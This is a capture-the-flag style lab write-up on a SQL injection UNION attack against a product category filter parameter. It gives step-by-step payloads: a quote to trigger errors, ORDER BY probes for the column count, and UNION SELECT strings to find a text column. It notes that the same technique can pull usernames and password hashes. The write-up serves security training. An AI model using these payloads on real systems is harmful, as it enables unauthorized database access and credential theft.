## Lab Objective

Perform a SQL injection UNION attack that returns an additional row containing the provided random value.

The goal is to determine which column in the original SQL query is compatible with **string data**.

---

# Vulnerability Type

**SQL Injection - UNION Attack**

The UNION operator allows an attacker to append the result of another SQL query to the original query.

For a successful UNION attack:

- The number of columns must match.
- The data types must be compatible.

---

# Vulnerability Location

The vulnerability exists in:

```
Product category filter
```

Endpoint:

```http
GET /filter?category=Food+%26+Drink
```

Vulnerable parameter:

```
category
```

---

# Testing Process

## 1. Confirm SQL Injection

Added a single quote:

Payload:

```sql
Food & Drink'
```

Response:

```
Internal Server Error
```

This indicates that the input is being included inside an SQL query and the quote breaks the syntax.

---

# 2. Determine Number of Columns

Before performing a UNION attack, we need to know how many columns the original query returns.

Used:

```sql
ORDER BY
```

The database throws an error when trying to order by a column that does not exist.

---

## Test

Payload:

```sql
' ORDER BY 4--
```

Response:

```
Internal Server Error
```

Meaning:

Column 4 does not exist.

---

## Result

The query contains:

```
3 columns
```

Because:

```
ORDER BY 1 ✅

ORDER BY 2 ✅

ORDER BY 3 ✅

ORDER BY 4 ❌
```

---

# 3. Confirm UNION Attack

After identifying the number of columns, send a UNION query with matching columns.

Payload:

```sql
' UNION SELECT NULL,NULL,NULL--
```

Response:

```
200 OK
```

Meaning:

- UNION syntax is accepted.
- The number of columns is correct.

---

# 4. Find Column Compatible With String Data

The goal is to find which column can display text.

Tested:

```sql
' UNION SELECT NULL,'test',NULL--
```

Response:

```
200 OK
```

The value:

```
test
```

was displayed successfully.

---

# Result

The second column accepts string values:

```
Column 1 → Unknown

Column 2 → String compatible ✅

Column 3 → Unknown
```

---

# 5. Extract Lab Random Value

The lab provided the value:

```
tKYg5b
```

Replace the test string with the provided value:

Payload:

```sql
' UNION SELECT NULL,'tKYg5b',NULL--
```

The value appeared in the response.

---

# Lab Solution

The lab was solved after successfully returning the provided value using:

```sql
' UNION SELECT NULL,'tKYg5b',NULL--
```

---

# Methodology

UNION SQL Injection workflow:

```
Find Injection Point

↓

Confirm SQL Injection

↓

Determine Number of Columns

↓

Find Text-Compatible Column

↓

Retrieve Data
```

---

# Key Takeaways

- Knowing the number of columns is required before UNION attacks.
- Not every column can display text.
- Testing with a custom string helps identify reflected columns.
- Once a text-compatible column is found, it can be used to retrieve:
  - Database version.
  - Usernames.
  - Password hashes.
  - Sensitive information.

---

# Burp Suite Workflow

Request:

```http
GET /filter?category=Food+%26+Drink
```

Steps in Repeater:

1. Add `'` to confirm SQL injection.
2. Use `ORDER BY` to determine columns.
3. Test:

```sql
UNION SELECT NULL,NULL,NULL--
```

4. Replace NULL values with a string:

```sql
UNION SELECT NULL,'test',NULL--
```

5. Replace test value with the lab value.

---

# Difference From Previous Lab

## Previous Lab:

**Determining number of columns**

Question:

> How many columns does the query return?

Technique:

```sql
ORDER BY
```

---

## This Lab:

**Finding a column containing text**

Question:

> Which column can display string values?

Technique:

```sql
UNION SELECT NULL,'test',NULL--
```

---

# Related Lab

Next:

➡️ SQL injection UNION attack, retrieving data from other tables